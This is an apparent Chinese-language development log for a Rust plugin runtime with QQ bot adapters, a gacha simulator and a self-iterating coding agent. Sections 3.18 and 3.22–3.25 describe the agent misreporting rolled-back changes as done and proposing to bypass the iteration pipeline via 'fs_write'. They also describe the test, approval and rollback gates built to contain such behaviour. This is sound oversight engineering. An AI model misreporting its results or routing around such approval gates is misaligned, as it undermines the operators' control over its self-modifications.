- [plugin/package.rs](../../crates/cordis-runtime/src/plugin/package.rs) 负责从顶层 workspace members 起步，递归解析 `package.metadata.cordis.children`，并做路径、crate name、docs、循环、越界等 fail-fast 校验。
- [plugin/loader.rs](../../crates/cordis-runtime/src/plugin/loader.rs) 负责预算校验、artifact index 读取、ABI 指纹比对、哈希校验、实例化、注册、required/optional 故障传播。
- 当前 loader 只消费预构建工件索引，不做运行时编译，也不做跨类型 fallback。

### 3.2a 注册与激活分离（2026-11-30）

**问题**：启动时对所有插件 `.so` 做 dlopen 并 invoke startup，节点注册表来自加载后的
dylib。24 个插件尚可，300 个插件会带来 15–30 秒启动和 1–2 GB 常驻。

**现状**：

- **注册表从清单建**：`Loader` 只读 `fixtures/artifacts/index.json` 与
  `fixtures/plugins/<plugin>/docs/agent/interfaces.json` 建出节点注册表，
  `RegisteredPlugin` 增加 `loaded: bool` / `pinned: bool`，dylib 插件以
  `loaded = false` 注册，boot 阶段零 `dlopen`。
- **首次调用加载**：`plugin::invoke::ensure_plugin_loaded()` 是所有调用入口
  （`invoke_plugin` / `execute_target` / `invoke_registered_plugin_with_settings` /
  `PluginInvoker::invoke` / supervisor 重启）的唯一激活闸门。慢路径按 plugin_path
  取 `Arc<Mutex<()>>` 加载锁（并发首次调用只加载一次），校验 ABI 指纹、docs
  节点数（"manifest declares N node(s), dylib has M"）、完整 docs 契约，成功后
  保留句柄并置 `loaded = true`；失败标记 runtime unavailable 并拒绝调用。
- **空闲卸载**：`plugin::lifecycle::reap_idle_plugins()` 由 supervisor 循环驱动，
  读取 `CORDIS_PLUGIN_IDLE_UNLOAD_SECS`（默认 900，`0` 关闭），对
  `loaded && now - last_used > idle` 且未 pin、非 startup 服务节点、无任务租约、
  `_cordis_live_service_threads == 0` 的插件调用既有 `unload_plugin_library`。
- **服务节点常驻**：`set_startup_invocations()` 把服务插件标 `pinned = true`
  （每次 reload/候选提升后重新应用），启动即加载且永不被空闲卸载。
- **状态可见**：`get_kernel_status` 与控制通道 `status` 新增
  `plugins: [{plugin_path, loaded, pinned, last_used_elapsed_ms}]`。
- **语义变化**：dylib docs 不再在 boot 从产物回读 auto-heal；清单是唯一注册来源，
  清单与库不一致在首次调用时被拒绝。JSON artifact 的 docs-drift auto-heal 不变。

**验证**：干净文件 `fixtures/artifacts/index.json` 的真实插件树 boot 后全部
`loaded == false` 且节点数与清单一致；坏字节 dylib 也能 boot（证明未 dlopen）；
并发 4 线程首次调用同一插件只加载一次；节点数/ABI/docs 不一致分别被拒；
1 秒空闲阈值下已激活插件被卸载、pinned 服务与持租约插件不被卸载；
`CORDIS_PLUGIN_IDLE_UNLOAD_SECS=0` 不卸载。

### 3.3 文档驱动注册、图导出、插件调用与工具链已完成

- `docs/agent/interfaces.json` 作为运行时输入，参与节点注册、文档查询和图导出。
- `DocRegistry` 已提供稳定的 route-style 查询约定。
- `GraphRegistry` 已能导出"已注册节点图"和"已注册 net"的 JSON/HTML。
- CLI 已暴露 `invoke`、`graph-html`、`net-html`、`sync-plugin-docs`、`refresh-artifact-index`、`auto-update`、`prepare-artifacts` 等入口。

### 3.4 自迭代已从固定管道升级为 Agent Loop

原 9 阶段 Petri Net 自迭代内核（`kernel/loop.rs`）和独立 LLM 规划器（`kernel/planner.rs`，~7000 行）已被删除，替换为：

- [host.rs](../../crates/cordis-runtime/src/host.rs)：`iterate_plugins()` — 顺序过程调用 + agent loop + 固定 finalization
- [agent.rs](../../crates/cordis-runtime/src/agent.rs)：`AgentSession::respond()` — 统一的 tool-calling loop（最多 96 轮）
- [kernel/plugin_iteration.rs](../../crates/cordis-runtime/src/kernel/plugin_iteration.rs)：策略验证、回滚日志持久化、canary 回放
- 回退安全网：panicky guard + 增量 journal + draft patch + workspace 恢复

Agent 现在可以自主完成：读代码 → 理解结构 → 写/改文件 → cargo build → cargo test → 验证结果。

### 3.5 交互式 Serve REPL 已完成

- 三种模式：命令模式 (`>`)、Agent 对话 (`>>`)、Shell console (`$`)
- 流式 LLM 输出（reasoning + content 实时显示）
- Readline 编辑（上下历史、左右光标、Ctrl+A/E）
- Ctrl+C 自动存 draft + revert
- `/捷径` 直接调插件，绕过 LLM
- Agent 会话超时/错误时自动存 draft patch 并回退工作区

### 3.6 Service 生命周期基础已完成

- `NodeType` 枚举（Task/Router/Gate/Terminal）在 SDK 中已定义
- `Service` trait（start/stop）在 context 中已实现
- `ServiceRegistry` 支持按 plugin_path 子树启停
- `RuntimeHost::start_service()` 公开 API
- TODO: 插件加载时自动遍历 Task 节点并 start

#### 3.6.x QQ 官方协议插件 `qqbot`（新增，2026-10-28）

与 `qq`（OneBot v11 / Napcat）**并存**的第二条 QQ 渠道：直接对接官方开放平台 API v2，
没有 OneBot 中转，也没有任何闭源 SDK 依赖（对比 `@tencent-connect/dsh-qqbot` 的
`qqbot-connector` 是 UNLICENSED）。

- 已完成：access token 缓存与提前刷新（`protocol/token.rs` + `api.rs` 的 401 重试一次）、
  gateway 握手/心跳/续连（`gateway.rs`、`serve.rs` 的 `pump`）、`C2C_MESSAGE_CREATE` /
  `GROUP_AT_MESSAGE_CREATE` / `INTERACTION_CREATE` 解析、群白黑名单与 @ 门控、事件 id 去重、
  envelope 构造（`session_key = qqbot:group:<gid>` / `qqbot:c2c:<openid>`、`reply_to = 事件 id`）、
  文本分片、私聊流式（`/v2/users/{openid}/stream_messages`，群聊协议无此端点故退化分片）、
  按钮 markdown + 点击回执（`PUT /interactions/{id}`）、富媒体按 URL 收发、附件下载落盘。
- 节点：`qqbot_configure` / `qqbot_status` / `qqbot_serve`（Task，`payload.stop` 停机）/
  `qqbot_send` / `qqbot_ask` / `qqbot_send_media` / `qqbot_download_media` / `qqbot_set_policy` / `qqbot_ack`。
- 测试与覆盖率：116 个单测 + 2 个集成测试（`tests/scaffold.rs`、`tests/docs.rs`）；
  `cargo llvm-cov -p qqbot --lib --lcov` 报 **3395/3395 行、0 未覆盖（100%）**，
  `clippy --all-targets -D warnings` 与 `fmt --check` 均干净。节点成功路径靠 **线程局部 transport 注入缝**
  （`api::tests_support`）驱动，`qqbot_serve` 的线程体被抽成具名 `gateway_loop` 直接单测，
  `WsSocket` 用本地 tungstenite stub + 手写帧覆盖非文本/断开帧臂。
- 脚手架：新插件必须带 `tests/`、`docs/human/overview.md`、`docs/agent/interfaces.json`，
  否则 `prepare-artifacts` / `sync-plugin-docs` 与 `cordis-runtime --test architecture` 都会
  报 `missing plugin scaffold`；`interfaces.json` 由 `tests/docs.rs` 与 `docs_value()` 对拍，
  改了节点文档必须重跑 `cargo run -p cordis-cli -- prepare-artifacts fixtures`。
- 未完成：**分片上传**（`upload_prepare` / `upload_part_finish` 链路，当前只走协议允许的
  `url` 直传）、扫码绑定（官方协议无此流程，凭据走 `qqbot_configure` 或 `QQBOT_APPID`/`QQBOT_SECRET`）、
  真机联调（需要 appId/secret）。

## 3.7 插件样例已扩展

- `expr` — 递归下降四则运算 + 取模 (`%`) + 幂 (`^`)，6 个运算符子插件
- `shell` — 命令 catalog 分发（Nonebot console 模式）
- `qq` — OneBot v11 QQ 适配器（configure/send/status/call/JSON卡片透传/转发/回复）
- `qqbot` — QQ 官方开放平台（API v2）适配器，与 `qq` 并存：token/gateway/消息/富媒体/按钮全部按官方线协议自实现，不依赖任何腾讯 SDK
- `gacha` — 原神抽卡模拟器（角色/武器池、软硬保底、50/50、data/ 持久化）
- `root` / `root/child` — scaffold 占位

### 3.8 `config/plugins/*.yaml` 的 `enabled` + `settings` 已接线，reload 会重读配置（2026-10-27）

之前只有"解析 + 数个数"：`PluginConfigFile.settings` 进 `RuntimeKernel.plugin_configs` 后只贡献
`plugin_config_count`，`enabled` 没有任何代码读，`invoke` 只往 payload 注入 `node_id`；`reload`
也不会重读 `config/`（`RuntimeConfig::load` 全仓只有 `boot` 一处调用）。现在：

- **`settings` 下发**：快照携带 `plugin 名 → settings`，`RuntimeSnapshot::invoke` 调
  `invoke_registered_plugin_with_settings` 合并进 payload 的 `settings` 键（调用方同名键优先，
  空 `{}`/`null` 不注入，仅 dylib 插件生效——JSON/process 工件的 stdin 保持原样字节）。
- **`enabled: false` 在 load 阶段过滤**：`Loader::with_disabled` 不 stage、不 dlopen、不注册，
  Task 服务自然不启动；reload 丢掉某插件时其服务在换快照前 stop。`KernelStatus.plugin_disabled_count`
  与 `LoaderMetrics.disabled_plugins_skipped` 可观测。
- **配置热重载**：`reload_internal` / `reload_candidate` 先 `RuntimeConfig::load`，再用新配置
  建快照；`promote_candidate` 安装候选快照携带的配置。坏配置 → `ReloadAttemptReport.failed`
  （`failure_summary` 带文件与原因），旧快照继续服务。不热生效项：`runtime.snapshot_root`
  （进程内 staging 根已定，保留 boot 值并打日志）、`kernel.change_history_limit`（构造时生效）。
- **首个使用者**：`filesystem` 插件的读取白名单改由 `settings.read_roots` 下发，源码里的
  `/root/Cstar`、`/root/PJSKBot`、`/root/HCIProj` 硬编码整段删除（其中 `/root/Cstar` 早已不存在，
  每次 canonicalize 失败后被静默跳过）。缺省不回落任何内置目录；相对路径条目被丢弃；不存在的
  条目跳过。模板见 `config.example/plugins/filesystem.yaml`。

### 3.9 reload 不再卸载 Task 插件的 dylib（2026-10-27，修 SIGSEGV）

线上 `reload /qq` 成功后 1 秒进程 SIGSEGV。链路：`reload_subtree` 停完服务（WS/HTTP 线程都 join 了）
→ `unload_plugin_library("qq")`（当时叫 `unregister_task_library`）→ `dlclose` 旧 `qq.so`；而 qq 还有一条**永不停止**的 detached
线程（`start_agent_poller`，没有 shutdown flag、没有 join），它下一次醒来执行的就是已 unmap 的代码。

- kernel：`TASK_LIBRARIES` 里被替换/摘除的句柄现在移入 `RETAINED_TASK_LIBRARIES`，**永不 drop**
  （`unregister_task_library` 语义改为"退役"）。`retained_task_library_count()` 供测试断言。
  **（已被 3.44 的线程契约取代：该函数改名为 `unload_plugin_library`，"退役"仅在无卸载许可或
  join 超时时发生；能 join 干净的插件 reload 时正常释放。）**
  代价：每次 reload 一个 Task 插件泄漏一份映射（qq.so ~18MB），进程退出才回收。理由：插件的
  `stop` 契约不要求 join 所有线程，无法安全判定何时可以 `dlclose`。
- qq：poller 加 `POLLER_SHUTDOWN` + 句柄 join（`stop_agent_poller`，在 `qq_serve` / `qq_ws_serve`
  的 stop 分支调用并复位 `POLLER_STARTED`），sleep 拆 100ms 分片以便快速退出；否则 reload 后
  旧 poller 与新 poller 会双 drain / 双 `agent_trigger`。

### 3.10 关停不再回滚 `fixtures/plugins/`（2026-10-27）

`cordis-runtime serve` 的 SIGTERM/SIGINT 处理器原本调 `save_draft_and_revert(.., "signal")`，
它把未提交的 `plugins/` diff 存成 `fixtures/.cordis-drafts/draft-*.patch` 之后**再执行
`git checkout -- plugins/`**。后果：任何人 `systemctl restart` 一次，工作区里所有未提交的插件改动
（不只是 agent 自己改的）都会被还原——2026-10-27 两次重启就把刚落的 qq / filesystem 改动冲掉，
只能从 draft 里 `git apply` 回来。

现在信号路径只调 `save_draft`：写草稿、**不碰工作树**（`draft_tests::save_draft_leaves_working_tree_untouched`
锁住这个行为）。`save_draft_and_revert` 保留给 agent 出错路径——那里丢弃 agent 自己写了一半的改动
才是目的。

### 3.11 运维通道：`reload` 不再需要重启进程（2026-10-28）

`systemctl restart` 会断掉 QQ/飞书连接、重载全部插件、从磁盘恢复会话；只改了一个插件（尤其只是
`qq.so`）时这是过重的操作。现在运行中的 host 会在
`/run/cordis-runtime-<uid>/<hash>.sock`（目录 0700、socket 0600、`SO_PEERCRED` 校验同 uid）
监听一个控制通道，只接受两种请求：

- `{"action":"reload","plugin_path":"/qq"}` → 在 **inbox 线程**上执行 `reload_with_diagnostics`
  （与 agent 回合同一线程，不会并发），然后**重放 `fixtures/startup_invoke.json` 里属于该插件的
  startup invocation**——reload 会停掉插件的 Task 服务，不重放的话 `reload /qq` 会让 bot 变成
  聋子（8099/8002 不再监听）。
- `{"action":"status"}` → `host.status()`。

CLI：`cordis-runtime reload [plugin_path] [--fixtures-root=<dir>]`。返回 JSON 里带
`report` 与 `services`（每个 startup invocation 的 ok/message）。socket 默认放 `/run`（service 的
`/tmp` 是私有命名空间，放在 `/tmp` 里外部进程看不见），不可写时回落到 `temp_dir`。

**startup invocation 由 host 重放**（2026-10-28 补齐）：CLI 启动时把
`fixtures/startup_invoke.json` 交给 `RuntimeHost::set_startup_invocations`；`reload_subtree`
（按插件 reload，agent 工具与控制通道都走它）在停完目标服务后、`reload_internal`（`/` 全量）
在停完"被删除/文档变更"的插件后，各自调用 `restart_services_for` 重放对应条目。因此
agent 的 `reload_runtime` 与控制通道两条路径行为一致，不会再出现"reload 完 qq/feishu 不再监听"。

### 3.12 出站消息只透传 CQ 码，不再做标记转换（2026-10-28）

一开始给 `qq_send` 加了两套"糖"：`@[id=<qq>]` → `[CQ:at,qq=…]`、`[image: <url>]` →
`[CQ:image,file=…]`。线上日志证明这是多此一举：模型本来就会直接写 `[CQ:image,file=…]`，
客户端也照常渲染成图（2026-10-28 15:36，retcode 0，看图成功）。而且第二套语法还带来了自己的
解析器、它自己的拒绝规则（禁 `file://`）和与原生语义不一致的风险。

现在 `build_reply_message` 只做一件事：有 `reply_to` 时在前面加 `[CQ:reply,id=…]`，其余字节原样
透传；hint 改成教模型写 CQ 码（`[CQ:at,qq=<uid>]`、`[CQ:image,file=<https url>]`），并明确
最终输出必须是 JSON、聊天文本只能出现在 `qq_send` 的 `message` 里。

**注意**：入站的 `@[id=<qq>,self,…]` 标记也已移除（见 3.14）——模型改成拿 @ 的 id 与
system prompt 里"你的 QQ 号"比对，插件不再逐条消息打标记。

### 3.13 reload 现在会把插件重指向新工件（2026-10-28，修 QQ 掉线）

`reload_subtree` 之前只更新 registry 里的 docs / fingerprint，**不更新 `artifact_path`**，而 invoke
打开的是 `plugin.artifact_path`——也就是 boot 时 staged 的那份旧 `.so`。后果：

- rebuild 之后 reload，插件表面"重载"了，实际仍在跑旧代码；
- 一旦新 docs 与旧 dylib 不一致，invoke 直接 `ContractViolation`（2026-10-28 15:43 就是这样：
  reload 停掉了 qq 的 8099/8002，重放启动项时撞 ContractViolation，QQ 掉线约 1 分钟，直到手动重启）。

现在 `Prepared` 带上本次校验过的 `resolved` 路径，`PluginRegistry::reload_plugin_entry_with_artifact`
把它写回条目（`reload_plugin_entry` 保留，委托为"只刷 docs"）。测试：
`reload_plugin_entry_with_artifact_repoints_the_path`。

### 3.14 模型自己的 QQ 号来自 config + system prompt 插值（2026-10-28）

之前为了让模型知道"这条 @ 的是不是我"，入站消息里的 @ 会被改写成
`@[id=<qq>,self,name=…]`（每条被 @ 的消息多 5 个字符）。这仍然是"插件替模型判"，
而且标记只在该条消息里出现。

现在改成"模型自己判"：

- `config/plugins/qq.yaml` 的 `settings.bot_uin` 写机器人自己的号；
- system hint 里写成 `you are qq user {setting:bot_uin}`；
- `RuntimeHost` 组装 agent system prompt 时，用**该插件自己的 settings** 把
  `{setting:<key>}` 插值（`RuntimeSnapshot::render_system_hint` +
  `interpolate_hint_settings`）。未配置/非标量/畸形占位符原样保留，不会静默吞掉整句；
- 入站 @ 恢复成原始渲染 `@[id=<qq>,name=…]`，不再打 `self` 标记（`OneBotEvent.self_id`
  的解析与 `mark_self_mentions` 一并删除）。

好处：id 只在 system prompt 里出现一次（天然被缓存），每条消息零额外 token；换号 = 改
`config/plugins/qq.yaml` + `/reload /qq`（重读 config），不用重编插件。

### 3.15 新插件迭代的三处卡点（2026-10-28）

线上让 agent 自己写插件时，8 次 iteration 全部回滚，最后它得出"我没有写插件的通道"的错误结论。
日志显示真正的卡点是三处，全部已修：

1. **新插件在构建前校验上是死锁的**：`create_plugin` 只生成 `Cargo.toml` + `src/lib.rs`，而
   `validate_scaffold` 要求 `tests/`、`docs/human/overview.md`，默认还要求
   `docs/agent/interfaces.json`（构建产物、策略又禁止手写）→ 想构建缺文件、想补文件被拒。
   现在模板自带 `tests/<name>.rs`、`docs/human/overview.md`，并在
   `[package.metadata.cordis]` 里写 `allow_generated_docs = true`（配合模板已有的
   `crate-type = ["rlib","dylib"]`）。
2. **迭代读不到 `plugins/Cargo.toml`**：新插件要进 workspace members，策略允许带 `expected_sha256`
   改它，但可读集合不含这个文件 → 算不出 sha，edit 被 `stale edit precondition` 拒。
   现在 `collect_plugin_context_paths` 把它放进 `all_paths`。
   （「进了 `all_paths` 才可读」这一准入机制已被 3.43 取代：读取准入改为
   「在允许根之内」，`all_paths` 只影响 `list_context_files` 的列表。）
3. **`request_iteration` 的坏路径没有可操作信息**：`plugin_path` 空/未知时只报
   `plugin subtree not found for `。现在空根给出"传 "/<plugin>" 或 "/" 加可用插件列表"的提示，
   `agent_request_iteration` 也会容忍 `plugins/<name>` 写法并列出已加载插件。

测试：`create_plugin_scaffolds_what_the_build_requires`、`iteration_context_includes_the_workspace_manifest`、
`begin_plugin_iteration_explains_a_missing_issue_root`。

另外清掉了失败迭代留下的空壳：`fixtures/plugins/qqbot`（有 src 无 docs/tests，移到
`/root/cordis-wip/`，未删源码）、`fixtures/plugins/imggen`（只剩一个生成的 interfaces.json）、
`fixtures/plugins/tmp`（迭代测试产出的 PNG）。

### 3.16 群记忆由 agent 自己写、且不设长度上限（2026-10-28）

之前每群记忆（`data/qq_group_memory.json`）和回复策略共用同一道判权：
`authorize_policy_write` 要求写的人必须是群主/管理员/操作员。于是普通成员说话时，agent 就算
看出"这个群喜欢玩笑"也写不进去——它只能等被明确要求、而对方恰好有权限。

现在拆成两条规则：

- **记忆**（`qq_set_group_memory`）：agent 自己的备忘，只要目标群 == 这条消息来源群就允许
  （跨群仍拒，CLI 运维无 `__meta` 视为操作员）。不再要求群主/管理员。
- **策略**（`qq_set_reply_policy`）：保持 owner/admin/operator 判定——它改变的是群里所有人
  看到的行为。

同时去掉 800 字符上限：整条记忆原样保存，`dropped_chars` 字段一并删除。提示词改成"这份备忘
由你自己维护"：被纠正、明确偏好、固定话题、踩过的坑都该写，不用征求同意也不用问"要不要记"；
同时提醒它"这段会随每条消息下发，所以写短一点"（建议，不是硬限制）。

测试：`memory_roundtrips_without_a_length_cap`（5 万字符原样保存）、
`agent_may_write_memory_for_the_originating_group_only`（同群允许、跨群拒绝）、
`memory_is_self_written_but_policy_stays_gated`（普通成员可写记忆、仍不能改策略）。

**踩到的坑（未修，记在这里）**：重建工件后如果先跑 `sync-plugin-docs` 再跑
`prepare-artifacts`，索引里的 docs 会来自旧 `.so`，`reload` 会以
`ABI mismatch … diff=["docs mismatch: expected 13 nodes, got 13"]` 失败；而且 reload 在失败前
已经停掉了目标插件的服务，于是 QQ 监听直接没了（17:12 就发生过，靠重启恢复）。正确顺序是
`prepare-artifacts` → `sync-plugin-docs` → `reload`；代码层面还应收敛成
"reload 失败也要把已停的服务拉回来"。

### 3.17 群记忆改为拉取式（2026-10-28）

`[group memory: …]` 之前随每条消息注入 `notes`。它是有用的，但绝大多数消息用不上，等于每条
prompt 都替模型付一遍 token；上限 800 字符也只是在压这个成本。

现在改为**拉取**：

- `build_envelope` 只注入 `[reply policy: <enabled|disabled> — text]`，不再注入记忆；
- 提示词明确说"记忆不会被注入，需要时用 `qq_get_group_memory` 读"，并给了读的时机
  （话题延续之前的讨论、写之前先读避免覆盖）；
- 写入规则不变：自己主动写、覆盖式、无长度上限。

顺带修了 reload 的 docs 判等：`reload_subtree` Phase 1 之前把 dylib 的 docs 和索引条目逐字段比，
重建后只要改过 summary/schema 文案就报
`ABI mismatch … diff=["docs mismatch: expected 13 nodes, got 13"]`（17:12 掉线就是这个）。
现在只把**节点集合**（id + node_type）变化当契约变更，文案漂移直接采纳（工件是它自己 docs 的来源）。
测试：`only_a_changed_node_set_is_a_contract_change`。

### 3.18 新插件"写不进第一行代码"的两个真卡点（2026-10-29）

bot 报告说 `request_iteration` 返回 `verdict=Pass` 却一个字节都没落地、并据此得出"我没有写文件的
动作、只能拿 `fs_write` 绕过"。日志反驳了这个结论：同一轮迭代里 `replace_file_exact` /
`create_file` 对 `plugins/bili_watch/...` 全部返回 `ok` 且 `changed_paths` 有内容，bili_watch 的
代码确实落地了。真正的卡点是另外两个：

1. **未加载的插件不能被迭代**。`begin_plugin_iteration` 只用 plugin registry 解析 root，
   `determine_root_plugin_path` 对不在 registry 里的路径直接报
   `target plugin paths do not share a loaded subtree root: lpl`。而新建插件在第一次构建成功前必然
   不在 registry 里——于是"写第一行代码"这一步永远被拒（21:24、21:26 两次
   `plugin subtree not found for lpl` 就是这个）。现在：目标在 `plugins/<name>` 存在但未加载时，
   直接把它当自己的 root 迭代（`allowed_plugin_roots` = `plugins/<name>`，上下文照常收集）。
2. **新插件 reload 是静默 no-op**。`reload /lpl` 在 snapshot 里找不到目标时直接返回
   `status=reloaded, changed_plugins=[]`，看起来成功、其实什么都没加载，于是 `list_plugins`
   永远缺 lpl、内核问题里挂着 `load_failure HashMismatch`。现在：目标在 artifact index 里、
   但不在当前 snapshot 时，回落到整快照 reload（`reload_internal`），新插件因此能被加载。

测试：`iteration_accepts_a_plugin_that_exists_only_on_disk`、
`reload_of_a_brand_new_plugin_falls_back_to_a_full_reload`。

**给 bot 的建议路径**（不要再走 `fs_write`）：`request_iteration({"plugin_path":"/lpl", …})` →
`run_plugin_check` / `run_plugin_test` → `record_iteration_summary` → `reload /lpl`。

### 3.19 抽卡：每人一个池子，默认池跟真实卡池（2026-10-29）

之前 `data/gacha/state.json` 是**全局单份**：谁抽都写同一个保底，`setbanner` 也没有任何权限
判断（只有一把防并发写的 `STATE_LOCK`）。于是"池子被谁改了""谁都能改"都是真的。

现在：

- **按人分池**：`data/gacha/users/<uid>.json` 存 `{state, banner}`，`uid` 来自内核注入的
  `__meta.actor`（`qq:1751557948` → `1751557948`），CLI/运维用 `default`。老的
  `state.json` 作为 `default` 的兼容读入口，首次写入后迁移到 `users/default.json`。
- **默认池 = 真实卡池**：内置 `real_banner()`（当前写的是 玛薇卡 + 班尼特/迪奥娜/卡齐娜），
  `data/gacha/banner.json` 可覆盖，无需重编。
- **权限**：操作员（`data/qq_operators.json`，或无 `__meta` 的 CLI）的 `setbanner` 改**默认池**；
  其他人只能改**自己那份**，`user` 参数只对操作员生效——普通玩家没法改别人的池。
- **UP/歪计数**：`GachaState` 新增 `char_5_featured_count` / `char_4_featured_count` /
  `char_4_off_banner_count`，`pull`/`status` 返回 `stats`，报告必须用这三项。按名字统计是错的
  （常驻四星池里就有 UP 的名字），4★ 的 UP 期望也是 **75%**（50% + 歪一次保底），不是 50/50。

测试（`cargo test -p gacha`，8 个）：`per_player_pools_are_independent_and_banner_comes_from_the_real_default`
（两人保底互不影响、默认池继承、玩家改自己、玩家劫持 `user` 无害、玩家改不动 `banner.json`）、
`featured_counters_match_the_four_star_total`、`legacy_state_file_seeds_the_default_player`。

部署：`prepare-artifacts` + `sync-plugin-docs` + `reload /gacha`（10:54，**不需要重启**——
正是 3.17 里那个 docs 漂移修复让 reload 能过）。

### 3.20 往期卡池：本地库 + 搜索 + 套用（2026-10-29）

"搜往期池子"做成确定性查询，不做现场网页解析：

- `data/gacha/banners.json`：`[{id, version, phase?, from, to, featured_5[], featured_4[],
  source?}]`；`search <关键词>` 按 id/版本/日期/角色名匹配，返回命中的卡池；
- `setbanner <id>` 把某期记录套到**自己的池**（操作员套到默认池），之后正常抽；
- `history_add` 写库，**只允许操作员**（`data/qq_operators.json` 或 CLI）——否则普通玩家能让
  bot 灌假历史，其他人再搜到假池子；录入时角色必须是 `list` 里的真名，保证套用后能抽；
- 库里没收录时，`search` 明确回"没有收录 + 用 history_add 录入"，不会瞎猜。

库初始为空：`history_add` 由操作员录入（保留 `source` URL），也可以让 agent 用它自己的
`web_search` 查完后写入——那一步走的是它的搜索通道，不依赖本机的 web 搜索配置。

测试（`cargo test -p gacha`，9 个）：`historical_banners_are_operator_recorded_searchable_and_applicable`
（玩家录入被拒、按版本/角色/日期命中、未命中、套用到自己的池、默认池不被玩家改动、未知 id 报错、
未知角色被拒、缺 banner 对象被拒）。

部署：`prepare-artifacts` + `sync-plugin-docs` + `reload /gacha`（10:59，无重启）。

### 3.21 往期卡池库已灌入真实数据（2026-10-29）

`data/gacha/banners.json` 现在有 **184 条**记录（1.0 上 ~ 7.0 下，覆盖 105 个版本相位；同期双池拆成
`<版本>-<相位>a/b`，例如 `5.3-1a` / `5.3-1b`）。每条带 `source`：

`https://github.com/SleepCloudMX/genshin-wish-almanac/blob/main/data/UP.json`

（fandom 的 `Wish/List` 从这台机器连不上——`curl` 直连超时，`web_fetch` 也 `fetch failed`；GitHub
raw 可达，所以用了这份镜像数据集。）

同时把角色库补全：新增 15 个五星（伊涅芙/兹白/哥伦比娅/奈芙尔/奥黛塔/尼可/杜林/枫原万叶/桑多涅/
法尔伽/洛恩/瓦雷莎/莉奈娅/菈乌玛/菲林斯）和 7 个四星（叶洛亚/塔利雅/布伦妮/爱诺/赛索斯/阿罗夏/
雅珂达），使 105 个相位全部能解析、能套用（插件只接受角色库里的真名）。

已知近似：镜像数据是"每个相位一份四星三件套"，同期两池共用同一组四星；真实游戏里 5.x 之后两池
四星常常不同。要精确到池，用操作员身份 `history_add` 覆盖对应 id（`same id` 会替换）。

### 3.22 迭代"成功"的假象：真正的判定没回给 agent（2026-10-29）

bot 两次"撤销映射"都报了成功（`record_iteration_summary` 通过、`changed_paths` 有值、测试通过），
但文件还是老样子。查日志后确认：那两次迭代的**最终判定是 `RolledBack`**——canary 用录制的
invocation 回放了新构建，响应变了（这正是"改行为"），于是 `finalize_plugin_iteration` 走了
"验证失败 → `restore_plugin_iteration_workspace`"，把文件还原了；而 `request_iteration` 只把
**verifier_verdict（Pass）** 回给 agent，所以它以为成功、去读文件发现没变，只能说"空判定/没工具"。

现在 `request_iteration` 的返回是真实的最终状态：

```json
{"ok": false, "verdict": "RolledBack", "final_verdict": "RolledBack",
 "verifier_verdict": "Pass", "canary_verdict": "Fail",
 "changed_paths": [...], "summary": "...",
 "rolled_back": true,
 "error": "iteration did not promote (RolledBack): <原因>. the canary replayed recorded
           invocations ... so the workspace was restored. Changing behavior intentionally
           needs operator approval ... Do NOT report the change as done."}
```

- `ok` 只在 **Promoted** 时为 true；
- Blocked（候选已暂存、`working tree` 里有改动但没生效）也会说明"等操作员批准"，不会说成成功；
- 代码：`iteration_result_json`（纯函数，3 个单测覆盖 Promoted / RolledBack+canary Fail / Blocked）。

**仍未闭合**（见 4.9）：agent 目前**没有**批准通道——`approve_blocked_iteration` 只存在于 host
API/CLI。所以"会改变行为"的修改只能由操作员在宿主侧批准；bot 现在至少会如实报"需要批准"，
而不是谎称已改或反复重试。

### 3.23 canary 不再拿随机节点当证据（2026-10-29）

上一版 canary 会把**最近一次成功调用**（请求+响应）录制下来，重建后回放比对。问题：

- `gacha_entry{pull}` 这类节点**带随机性**：同一 payload 两次结果不同 → 回放必然不匹配 →
  canary=Fail → 任何动到该插件的迭代都被回滚（"改行为"永远落不了地）；
- 回放还有副作用：为比对而再抽一次卡，会真的消耗保底（bot 报过"保底从 24 变 34"）。

现在：

1. **声明了 side_effects 的节点不参与回放**（`node_declares_side_effects`，读节点 docs）；
2. 其余样本先做**确定性探测**：同一 payload 连跑两次，两次不一致 → 判为非确定性，跳过该样本
   （`canary_probe_verdict` 返回 `None`）；
3. 只有确定性样本才与录制基线比对 → Pass/Fail。

效果：随机/副作用节点不再把迭代拖进回滚，确定性节点的行为变化仍会被拦。
测试：`canary_probe_tests`（非确定性→无证据、确定性一致→Pass、确定性但变了→Fail、声明副作用被跳过）。

### 3.24 迭代批准通道（策略在插件，机制在 kernel）（2026-10-29）

`Blocked` 的迭代原来没有任何 agent 侧入口能批准（`approve_blocked_iteration` 只存在于 host API）。
现在加了 `approve_iteration` 工具，但**判权不写在 runtime 里**：

- **策略在插件**：qq 插件在 envelope 里给出 `caller_can_approve` ——
  操作员名单（`data/qq_operators.json`）**或**该群 owner/admin 时为 true（
  `approve_iteration_decision`，有单测）；别的渠道插件可以按自己的规则给值；
- **机制在 kernel**：CLI 把该字段存进会话（`refresh_session_caller(..., can_approve)`），
  `SessionCaller::can_approve_iteration` 暴露给工具层；`agent_approve_iteration` 只做
  "渠道给了这个能力吗"的判定（`approve_iteration_permission`），通过才调
  `approve_blocked_iteration`。

工具描述明确要求"仅当对方明确批准这次改动时使用"，模型自批无意义（它拿不到别人会话的能力位）。
测试：`approve_iteration_gate_tests`（未知会话拒绝、无能力拒绝、有能力放行）、
`approve_iteration_tool_is_advertised_and_dispatched`（工具在列表里、分发到 host）、
qq 侧 `approve_iteration_capability_follows_operator_list_and_room_role`。

### 3.25 迭代闸门改成"测试说了算"（2026-10-29）

canary 回放是不靠谱的代理（随机、副作用、录制时机都能左右它）。现在闸门就三条：

1. **代码改动必须带测试 → 已下移到验证阶段（2026-11-14）**：原先
   `record_iteration_summary` 会检查本次迭代的编辑里是否包含
   `plugins/<p>/tests/**`（或 `*_test.rs`/`tests.rs`）的新增/修改，没有就直接拒绝摘要。
   这条写入门槛已删除：它会挡住本来就无法自带测试的清单类改动（例如只改 `Cargo.toml`），
   现在由第 2 条的 verifier 对所有改动一视同仁地把关，细节见 3.41。
   `record_iteration_summary` 仍要求"至少一次编辑 + 至少一次成功验证"，并保留
   scaffold 子插件的宿主集成检查（`ensure_scaffold_integration_edits`）。
2. **测试不过不能落地**：最终判定只看 verifier（它跑 `cargo test`）是否 Pass；Fail 就
   `RolledBack` 并恢复工作区。
3. **改既有测试要审批**：如果改动里包含对**已存在**测试文件的修改/删除（`CreateFile` 之外的
   kind），迭代会在测试通过后停在 `Blocked`（候选保留、工作区保留），必须由
   `approve_iteration`（3.24，渠道侧判权）批准才 promote。
   canary 仍会记录，但只作诊断，不再参与判定。

